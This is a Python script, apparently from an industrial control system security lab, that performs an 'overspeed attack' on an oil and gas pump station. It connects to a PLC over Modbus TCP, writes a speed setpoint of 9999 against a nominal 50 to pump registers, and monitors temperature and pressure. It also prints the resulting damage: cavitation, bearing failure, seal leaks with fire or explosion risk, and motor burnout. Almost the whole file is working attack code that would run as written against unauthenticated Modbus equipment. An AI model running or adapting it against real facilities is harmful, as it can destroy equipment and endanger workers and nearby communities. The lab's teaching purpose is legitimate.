#!/usr/bin/env python3
"""
Lab 3 — Overspeed Attack: Oil & Gas Pump Station
Writes maximum speed to pump setpoint registers.
Causes cavitation, bearing failure, and mechanical seal damage.

Run: python3 scripts/03_overspeed.py
     python3 scripts/03_overspeed.py --pump 1 --speed 500
     python3 scripts/03_overspeed.py --restore
"""
import os, sys, time, argparse
from pymodbus.client import ModbusTcpClient
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.2.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

PUMP1_SPEED_HR = 10   # %QW10 — pump1_speed_in (holding register)
PUMP2_SPEED_HR = 20   # %QW20 — pump2_speed_in
PUMP1_SPEED_IR = 10   # %IW10 — pump1_speed_out (actual readback)
PUMP2_SPEED_IR = 20   # %IW20 — pump2_speed_out
PUMP1_TEMP_IR  = 11   # pump1_temp
PUMP2_TEMP_IR  = 21   # pump2_temp
PUMP1_PRES_IR  = 12   # pump1_pressure
PUMP2_PRES_IR  = 22   # pump2_pressure

NOMINAL_SPEED = 50


def show_pump_metrics(client):
    ir = client.read_input_registers(0, count=24, slave=1)
    hr = client.read_holding_registers(0, count=24, slave=1)
    if ir.isError() or hr.isError():
        return
    i, h = ir.registers, hr.registers
    print(f"  {'Pump':<8} {'Speed set':<12} {'Speed out':<12} {'Temp':<10} {'Pressure'}")
    print(f"  {'-'*55}")
    for p, hri, iri, tempi, presi in [("Pump 1", 10, 10, 11, 12), ("Pump 2", 20, 20, 21, 22)]:
        spd_col = Fore.RED if h[hri] > 200 else Fore.GREEN
        print(f"  {p:<8} {spd_col}{h[hri]:<12}{Style.RESET_ALL} {i[iri]:<12} {i[tempi]:<10} {i[presi]}")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--pump",    choices=["1", "2", "both"], default="both")
    parser.add_argument("--speed",   type=int, default=9999)
    parser.add_argument("--restore", action="store_true")
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  Overspeed Attack — {PLC_IP}:{PLC_PORT}")
    print(f"  Target speed: {args.speed}  (nominal: {NOMINAL_SPEED})")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    client = ModbusTcpClient(PLC_IP, port=PLC_PORT)
    if not client.connect():
        print(f"{Fore.RED}[!] Cannot connect{Style.RESET_ALL}")
        sys.exit(1)

    print(f"{Fore.YELLOW}[*] Current state:{Style.RESET_ALL}")
    show_pump_metrics(client)

    target = NOMINAL_SPEED if args.restore else args.speed
    label  = "RESTORING" if args.restore else "ATTACKING"

    print(f"\n{Fore.RED if not args.restore else Fore.GREEN}[*] {label} — writing speed setpoints...{Style.RESET_ALL}")
    if args.pump in ("1", "both"):
        r = client.write_register(PUMP1_SPEED_HR, target, slave=1)
        print(f"  HR[10] pump1_speed_in → {target}  [{'OK' if not r.isError() else 'FAILED'}]")
    if args.pump in ("2", "both"):
        r = client.write_register(PUMP2_SPEED_HR, target, slave=1)
        print(f"  HR[20] pump2_speed_in → {target}  [{'OK' if not r.isError() else 'FAILED'}]")

    if not args.restore:
        print(f"\n{Fore.YELLOW}[*] Monitoring effect (10s):{Style.RESET_ALL}")
        for tick in range(10):
            time.sleep(1)
            print(f"\n  t+{tick+1}s:")
            show_pump_metrics(client)

        print(f"\n{Fore.RED}  Physical impact of overspeed:{Style.RESET_ALL}")
        print(f"  • CAVITATION — vapour bubbles implode inside pump casing")
        print(f"  • Bearing failure from excessive centrifugal load")
        print(f"  • Mechanical seal damage → fluid leak → fire/explosion risk")
        print(f"  • Motor winding burnout from sustained overcurrent")
        print(f"\n  Restore: python3 scripts/03_overspeed.py --restore\n")

    client.close()


if __name__ == "__main__":
    main()
